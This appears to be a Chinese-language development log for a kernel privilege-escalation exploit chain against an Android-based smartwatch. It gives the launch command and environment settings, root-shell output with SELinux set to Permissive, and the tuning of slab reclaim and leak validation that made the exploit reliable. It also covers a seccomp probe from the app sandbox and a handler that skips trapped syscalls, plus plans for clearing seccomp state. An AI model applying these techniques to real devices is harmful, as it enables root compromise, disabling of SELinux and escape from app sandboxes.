# Round 68 — AFU 拿到 root，外加两个真 bug（2026-09-30 22:20–23:00）

设备：TicWatch Pro 5（dace，5.15.144-android13-8-gc8ae98590581-ab151，S/N `C101X36101815`）。
全程 bootloader 锁定、systemless / partitionless。

---

## 0. 一句话结论

1. **AFU（解锁后）第一次成功拿到 root**，而且是最干净的一次：三次 walk 全部 `attempt=1` /
   `route won seq=1`，设备没有重启。
2. 之前 AFU 五次全崩的原因不是"时机不对"，而是 **reclaim 的广度不够**：`presteal` 在目标
   free 前一刻释放 ~1040 个 order-2 块，而 reclaim 只扫 416 个 —— 永远碰不到不是下一个
   就被弹出的那个目标。把广度提到 1248 就通了。**这是默认值改动，BFU 也一并受益。**
3. 顺带修掉一个**验证漏洞**：mm_struct 泄漏的边界检查用的是 48/64 GiB 的编译期常量，
   而这块表只有 1.77 GB 内存 ⇒ 一次**假的 KernelSnitch 碰撞**（26.7 GiB 处）被放行，
   walk 直接打在没映射的 direct-map 地址上 panic。现在边界收成 `2 × dram`，坏泄漏变成
   **可重试的拒绝**。
4. App 域（untrusted_app）的新阻塞点定位到 **`setresgid` 被 app 的 seccomp 过滤器 trap**，
   而 payload 的凭证归一化正好调它 ⇒ payload 自杀。已加 SIGSYS 容忍处理。

---

## 1. AFU 成功：`gl_dace114` FLUSH=1 PAIRS=48

```
pre : State: RUNNING_UNLOCKED  enforce=1  bootid=79ed90a1
cmd : cd /data/local/tmp && GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=1 \
      GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FLUSH=1 GHOSTLOCK_PAIRS=48 \
      GHOSTLOCK_CHILD_EXIT_SECS=45 nohup ./gl114 >>afu3.log 2>&1 &
```

```
[+]   [ckpt] enforce=0 -- write LANDED before the join
[*] mcast route won seq=1
[GLROOT] payload: doors open
[GLROOT] shell up
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
enforce=Permissive
```

事后校验（**bootid 未变 ⇒ 没有重启**，uptime 858s → 939s）：

```
$ /data/local/tmp/su -c 'id' </dev/null   → uid=0(root) gid=0(root)   Permissive
$ /data/local/tmp/su -c 'ls -ld /data/adb; head -c40 …/settings_secure.xml'
  drwx------ 2 root root 3452 1970-01-12 07:31 /data/adb
  (600 system:system 的 settings_secure.xml 可读) ✔
```

三次 walk 的几何（W1 + W2 两发 + W3）：

```
W1  [slab] mm 800->784 (-16) slabs 50->49 -> target slab discarded
    [spray] reclaim: pairs=48 used=48 queued_frag_pages=1248 attempts=48
    prepare_kernel_page ok attempt=1 +2229ms    mcast route won seq=1
W2  [slab] mm 1056->1040 (-16) slabs 66->65 -> target slab discarded
    [spray] reclaim: pairs=48 used=48 queued_frag_pages=1248
    prepare_kernel_page ok attempt=1 +2444ms    mcast route won seq=1
W3  mcast route won seq=1
```

---

## 2. 为什么是"广度"（这是本轮真正的答案）

### 2.1 BFU 和 AFU 的几何**逐字节相同**

| | BFU（成功） | AFU（当时五次全崩） |
|---|---|---|
| `pairs / used` | 16 / 16 | 16 / 16 |
| `queued_frag_pages` | 416 | 416 |
| `attempts` | 16 | 16 |
| `pool` | `held=1040 rel_pairs=40` | `held=1040 rel_pairs=40` |
| `target slab discarded` | ✔ | ✔ |
| `prepare_kernel_page` | ok attempt=1 | ok attempt=1 |
| **后台 churn** | **33 pages/s** | **545–4221 pages/s** |

`[slab]`/`[reclaim]`/`[pool]` 全部一致，`discard` 与 `prepare` 都报成功 ⇒ **不是分配器状态
"看起来"不同，也不是 discard 失败**。唯一可测的差异是背景分配速率（20–100×）。

### 2.2 真正的机制：reclaim 扫不到目标

`presteal_pool(0)` 在 `close(memfd_leak)` 前**一条指令**的位置释放 ~1040 个 order-2 块
（设计目的：把 `pcp->count` 顶过 `high`，让目标那次 free 走到 buddy，从而可被
`__rmqueue_fallback()` 的 relabel 捞回）。于是 window 里排着 1040 个刚释放的块，
而 reclaim 只发 416 个 frag 页：

- 目标恰好在下一个被弹出的位置 → 命中（**BFU 一直是这种情况**）
- 目标在队列底部 / 落在 migrate 类型不匹配的 pindex → **416 个碎片永远走不到它**

也就是说 **BFU 的成功一直是"运气"，不是"稳健"**；AFU 只是把运气用完了。
把广度提到 `48 pairs × 26 = 1248 > 1040`，sweep 变成穷举而不是抽签。

### 2.3 默认值改了

- `SKB_RECLAIM_PAIRS` 16 → 64（上限）
- `reclaim_pair_count()` 默认返回 **48**（`GHOSTLOCK_PAIRS` 仍可覆盖）

验证：
- AFU：三次 walk 全 `attempt=1` → root（§1）
- BFU：`gl_dace115`（新默认，无 env）→ `su -c 'id -u'` = 0，两次 prepare 都 attempt=1

---

## 3. 修掉的验证漏洞：坏的 mm_struct 泄漏会 panic 而不是重试

### 3.1 现场

App 域 BFU 一次 `full` 崩溃的 pstore（`pstore/app_dmesg-ramoops-0.txt`）：

```
Unable to handle kernel paging request at virtual address ffffff8639034e80
Internal error: Oops: 0000000096000005 [#1] PREEMPT SMP
CPU: 1 PID: 8537 Comm: gl
pc : rt_mutex_adjust_prio_chain+0x1b0/0x14c0
```

对照同一次运行的应用日志：

```
[spray] mm_struct leaked=0xffffff8639036400  slab_base=ffffff8639034000
mcast route enter … page=ffffff8639034000 lock=ffffff8639034e80
```

故障地址就是我们的 fake lock。但 `ffffff8639034e80` 是 **direct map 里 26.7 GiB 处**，
而这块表一共只有 1.77 GB 内存（valid 泄漏的历史值：0.93 / 1.09 / 1.6 / 1.73 GiB 偏移）。
⇒ **KernelSnitch 这次是假碰撞**，目标页根本不存在。

### 3.2 根因

```c
/* util.c */
if (leaked == (uintptr_t)-1 || leaked < KERNELSNITCH_IDENTITY_START ||
    leaked >= g_direct_map_end) { …拒绝… }
```

`g_direct_map_end` 默认来自编译期 `DIRECT_MAP_END` = `IDENTITY_START + 48 GiB`
（实测日志 `was ffffff9000000000`，即 64 GiB）。**在 1.77 GB 的机器上等于没有检查。**

### 3.3 修法（`gl_dace116`）

`apply_iomem_cache()` 里本来就在算 `dram = sysconf(_SC_PHYS_PAGES) * pagesize`。
现在先用它把边界收紧，再考虑 iomem dump：

```c
tight_end = KERNELSNITCH_IDENTITY_START + 2 * dram;   /* 1.77GB → 3.5GB 窗口 */
if (tight_end < g_direct_map_end) g_direct_map_end = tight_end;
```

判据收紧为整个 slab 都要落在窗口内：`leaked + ORDER_SIZE > g_direct_map_end → 拒绝`。

实测：

```
[*] direct map: dram=1774 MB -> end=ffffff80ddcc8000 (was ffffff9000000000)
[*] [spray] leaked=ffffff8067362800 slab_base=ffffff8067360000 frag_offset=+0x2800
```

即有效泄漏照常接受，26.7 GiB 那种直接拒绝。
**收益：坏泄漏从"panic 一次"变成"prepare 返回 0 → 重试"**，所以 App 的
`GHOSTLOCK_MAX_ATTEMPTS` 从 1 提到 **3**（进程内重试，不用重新拉起 App）。

---

## 4. App 域（untrusted_app）的新阻塞点：seccomp trap 掉了 `setresgid`

给 App 壳加了 `--es mode seccomp`（跑 `--seccomp-probe`，零内核写入），真机结果：

```
Uid: 10083   Seccomp: 2   Seccomp_filters: 1
SIGSYS handler installed (a hit below = filtered)
capget                 ret=0
capset(no-op)          ret=-1 errno=22
setresuid(0,0,0)       ret=-1 errno=1   (EPERM —— 过滤器放行，内核按凭证拒绝)
setresgid(0,0,0)       *** SIGSYS: BLOCKED BY SECCOMP ***
prctl(NO_NEW_PRIVS)    ret=0
ptrace(TRACEME)        ret=0
```

**`setresgid` 被 app 的 seccomp 过滤器 trap**（TRAP 的默认动作是终止进程）。
而 payload 的凭证归一化（Round 67b 为修 `su` 加的）正好是：

```c
syscall(__NR_setgroups, 0, NULL);
setresgid(0, 0, 0);      /* ← 这里自杀 */
setresuid(0, 0, 0);
```

对应现象就是父进程只看到：

```
[-] ORACLE child exit: exited=0 code=-1 signalled=1 sig=31
[-] W2 failed after 15 rounds
```

（shell 域永远看不到：`no app seccomp filter (adb/shell flow); skipping W3`。）

**修法（`gl_dace117`）**：payload 里先装 SIGSYS 容忍 handler（打印
`siginfo.si_syscall` 后返回，内核会跳过该 syscall），再做凭证归一化。这样 trap 从
"致命"降级为"被跳过的一条 syscall"。

> 注意：execve 会重置信号处置，所以 exec 出来的 `sh` 仍然受 app 的过滤器约束 ——
> 那要靠 W3（清 `TIF_SECCOMP` / `seccomp.mode`）解决，本轮没走到。

---

## 5. 本轮实测账本

| 场景 | 二进制 | 结果 |
|---|---|---|
| AFU + enforcing（shell 域） | gl114 FLUSH=1 PAIRS=48 | **ROOT**，三 walk 全 attempt=1，无重启 ✔ |
| AFU + enforcing（shell 域） | gl114 PAIRS=48 `--spray-only` | `queued_frag_pages=1248` ✔（安全预检） |
| BFU（shell 域） | gl115（新默认 48） | ROOT，两次 prepare attempt=1 ✔ |
| BFU（shell 域） | gl116（新边界） | ROOT（try 1）；try 2 崩（已知 ~1/10 间歇） |
| BFU（App 域） | gl116 MAX_ATTEMPTS=3 | W1 `route won` + W2 `route won` + `second write routed=1`，随后子进程 SIGSYS 死 → W2 判负 |
| BFU（App 域） | gl116 `--spray-only`/seccomp | `queued_frag_pages=1248`；`setresgid` trap 证据 ✔ |
| BFU（App 域） | gl117 | 起跑时 `enforce=0`（上一轮 W1 已落地）⇒ W1 被短路、单跑 W2 ⇒ 已知必崩，**未构成对 gl117 的判定** |

---

## 6. 下一步（按性价比）

1. **在干净 BFU（`enforce=1`）上跑一次 App `full`**，验证 `gl_dace117` 的 SIGSYS 容忍是否
   把 App 域走通。必须从 enforcing 起跑，否则 W1 短路、单跑 W2 必崩。
2. 若 App 域 W2 通过、卡在 W3，就用同一套 `--seccomp-probe` 把"清 `TIF_SECCOMP` 需要写
   哪个字节"定位出来（现有 W3 判据在 Shell 域从未真正执行过）。
3. App 域 `su` 的 exec 后过滤器问题：若 W3 通不过，`sh` 仍会被 trap，需要另外处理
   （或在 payload 里直接把 `sh` 换成自实现的最小 exec 路径）。
4. 稳定性：`bfu_hunt.sh` 仍可用；现在单次链的成功率应当更高（广度穷举 + 坏泄漏重试）。
